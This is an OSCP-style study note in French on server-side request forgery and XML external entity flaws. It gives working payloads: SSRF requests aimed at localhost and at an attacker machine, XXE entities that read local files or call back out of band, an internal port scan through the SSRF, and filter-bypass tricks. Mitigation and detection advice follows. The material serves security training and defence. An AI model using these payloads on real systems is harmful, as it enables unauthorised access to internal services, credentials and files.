---
lang: fr
title: "SSRF et XXE : faire demander par le serveur"
permalink: /posts/ssrf-and-xxe-making-the-server-ask/
date: 2026-12-27 13:10:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, ssrf, xxe]
description: "Deux failles au même résultat : une requête envoyée de l'intérieur. Comment les confirmer, quoi atteindre, et comment les bloquer."
---

## Quand l'utiliser

- **SSRF** : quand un paramètre contient une adresse, ou quand le serveur va chercher quelque chose : aperçu de lien, import, webhook, génération de PDF.
- **XXE** : quand l'application lit du XML, y compris là où il se cache : SOAP, images SVG, documents Office.

## Commandes rapides

SSRF : d'abord vers votre machine, puis vers le serveur lui-même.

```bash
python3 -m http.server 8000
curl -s --data-urlencode 'url=http://10.10.14.5:8000/test' http://10.10.10.10/preview
curl -s --data-urlencode 'url=http://127.0.0.1:8080/' http://10.10.10.10/preview
```

XXE : d'abord une entité inoffensive.

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY test "it-works"> ]>
<order><name>&test;</name></order>
```

Si `it-works` apparaît dans la réponse, les entités sont résolues. Ensuite un fichier :

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY file SYSTEM "file:///etc/hostname"> ]>
<order><name>&file;</name></order>
```

## Comment ça marche

Dans les deux cas, la requête part du serveur. Elle traverse le pare-feu de l'intérieur, et atteint des services qui font confiance au réseau local.

### SSRF : quoi atteindre

| Cible | Intérêt |
|---|---|
| `127.0.0.1` sur d'autres ports | interfaces d'administration sans mot de passe |
| adresses internes | machines invisibles de l'extérieur |
| `169.254.169.254` | métadonnées cloud, parfois des [clés temporaires](/posts/aws-metadata-and-temporary-keys/) |
| `file:///` | fichiers locaux, si la bibliothèque l'accepte |

Scannez les ports locaux, en filtrant sur le message d'un port fermé :

```bash
ffuf -w <(seq 1 10000) -u http://10.10.10.10/preview -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'url=http://127.0.0.1:FUZZ/' -fr 'Connection refused'
```

Sur AWS, la version 2 du service de métadonnées exige un en-tête et une requête préalable, ce qu'une SSRF simple ne sait pas faire.

### SSRF : quand l'adresse est refusée

| Contrôle | Quoi tester |
|---|---|
| interdit `127.0.0.1` | `127.1`, `[::1]`, `2130706433`, un nom qui se résout en 127.0.0.1 |
| exige un domaine au début | `http://allowed.local@127.0.0.1/` |
| ne vérifie que la première adresse | une redirection de votre serveur vers l'adresse interne |

La dernière ligne est la plus courante : l'application vérifie ce que vous donnez, puis suit une redirection sans revérifier.

### XXE : quand rien ne s'affiche

Déclarez une entité paramètre qui contacte votre machine :

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY % out SYSTEM "http://10.10.14.5:8000/xxe"> %out; ]>
<order><name>test</name></order>
```

Une requête reçue prouve la faille. La suite, comme envoyer un fichier par une DTD externe, dépend de l'analyseur et du contenu du fichier.

PHP a un filtre utile pour lire du code source sans casser le XML : `php://filter/convert.base64-encode/resource=index.php`.

## Erreurs fréquentes

- **Conclure d'un message d'erreur.** « Adresse invalide » peut arriver après la requête. Regardez votre serveur.
- **Lire `/etc/passwd` quand la valeur a une longueur limitée.** Commencez par un fichier court, `/etc/hostname`.
- **Un fichier avec `<` ou `&` en XXE.** Il casse le XML. Encodez-le avec le filtre PHP.
- **Oublier le JSON.** Certaines API acceptent aussi le XML si vous changez `Content-Type`.
- **Tester la bombe d'entités (« billion laughs »).** C'est un déni de service. Ne le faites pas sans accord.

## Détection et atténuation

- SSRF : une liste de destinations autorisées, résoudre le nom puis vérifier **l'adresse réellement utilisée**, refuser les redirections, et n'accepter que `http` et `https`.
- Filtrer le trafic sortant du serveur d'application. C'est la seule mesure qui marche encore quand le code se trompe.
- Dans le cloud, exiger la version 2 du service de métadonnées.
- XXE : désactiver les DTD et les entités externes dans l'analyseur. Les bibliothèques récentes le font souvent par défaut : vérifiez la vôtre.
- Alerter sur les requêtes d'un serveur web vers `169.254.169.254` ou vers des ports internes inhabituels.

## Références

- [OWASP : SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP : XXE Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [PortSwigger : SSRF](https://portswigger.net/web-security/ssrf) et [XXE](https://portswigger.net/web-security/xxe)
